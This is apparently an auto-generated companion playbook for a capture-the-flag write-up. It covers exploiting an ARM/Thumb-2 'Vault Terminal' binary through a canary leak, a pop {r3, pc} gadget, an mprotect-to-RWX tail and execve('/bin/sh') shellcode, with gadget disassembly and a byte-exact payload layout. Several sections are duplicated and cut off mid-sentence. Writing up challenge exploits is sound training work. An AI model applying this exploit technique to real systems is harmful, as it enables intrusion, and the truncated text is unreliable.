# PWN#Alpha — Vault Terminal (ARM)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D44E83CBC548F148`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/pwn/pwn-alpha.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn-alpha.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** Unknown
**Difficulty:** 

## Description

Third recompile of the same "Vault Terminal" source, this time ARM/Thumb-2, dynamically linked and stripped — and, like PWN#Beta (MIPS), the downloaded binary's .data has been deliberately scrubbed so it segfaults in its own obfuscated entry stub before ever reaching main (see §1). Static analysis (capstone, Thumb mode) of the small (0x484-byte) app .text was still enough: same 64-byte buffer, 65-byte name read (1-byte canary overflow, same leak trick as PWN#Delta), 150-byte message read (0x96) reaching well past the saved return address. Because this binary is dynamically linked with no system() import and no stack-popping gadget for r0-r3 anywhere in the tiny app code, a classic ret2libc w

## Concept

Third recompile of the same "Vault Terminal" source, this time ARM/Thumb-2, dynamically linked and stripped — and, like PWN#Beta (MIPS), the downloaded binary's .data has been deliberately scrubbed so it segfaults in its own obfuscated entry stub before ever reaching main (see §1). Static analysis (capstone, Thumb mode) of the small (0x484-byte) app .text was still enough: same 64-byte buffer, 65-byte name read (1-byte canary overflow, same leak trick as PWN#Delta), 150-byte message read (0x96) reaching well past the saved return address. Because this binary is dynamically linked with no system() import and no stack-popping gadget for r0-r3 anywhere in the tiny app code, a classic ret2libc w

## Objective

Reproduce the documented solution for PWN#Alpha — Vault Terminal (ARM) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. The reused mprotect-shellcode gadget
- 5. Byte-exact chain (message buffer, 84 bytes)

## Tools

python, objdump, file, radare2

## Phases

### exploitation: 3. The reused mprotect-shellcode gadget

execution jumps straight into it (r3+1). The only missing piece is getting an attacker-chosen value into r3 on the way in — solved by a clean, pre-existing pop {r3, pc} at 0x676 (tail of an unrelated dead function) reached directly via the hijacked LR.

Documented artifact:
0x9c2: mov  r0, r3
0x9c4: movw r1, #0xf000
0x9c8: movt r1, #0xffff        ; r1 = 0xfffff000
0x9cc: ands r0, r1              ; r0 = page_align_down(r3)
0x9ce: movs r1, #1
0x9d0: lsls r1, r1, #0xc        ; r1 = 0x1000
0x9d2: movs r2, #7              ; PROT_READ|WRITE|EXEC
0x9d4: movw r7, #0x7d           ; SYS_mprotect = 125
0x9d8: svc  #0
0x9da: add.w r3, r3, #1         ; set Thumb bit
0x9de: bx   r3

### analysis: 5. Byte-exact chain (message buffer, 84 bytes)

trace showed the app's own code executing at 0x4009e0 etc.) and cross-checked against the leaked partial LR low bytes. Flow: vuln → pop{r3,pc} sets r3=BUFFER_ADDR → mprotect-tail makes that page RWX → bx r3+1 jumps into our own shellcode → execve("/bin/sh",0,0).

Documented artifact:
[0:28)   Thumb shellcode (keystone-assembled): mov r0,pc; add r0,#0x10; mov r1,#0; mov r2,#0;
         mov r7,#11 (execve); svc #0;  then b"/bin/sh\x00"  (20 bytes code + 8 bytes string)
[28:64)  filler
[64:68)  p32(leaked_canary)
[68:72)  filler (old r7 — unused)
[72:76)  p32(0x400676 | 1)        # pop {r3, pc}
[76:80)  p32(BUFFER_ADDR)         # -> r3  (points at offset 0 of this very buffer = shellcode)
[80:84)  p32(0x4009c2 | 1)        # -> pc  (mprotect-tail gadget)

**Expected:** showed the app's own code executing at 0x4009e0 etc.

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/pwn/pwn-alpha.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/pwn/pwn-alpha.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
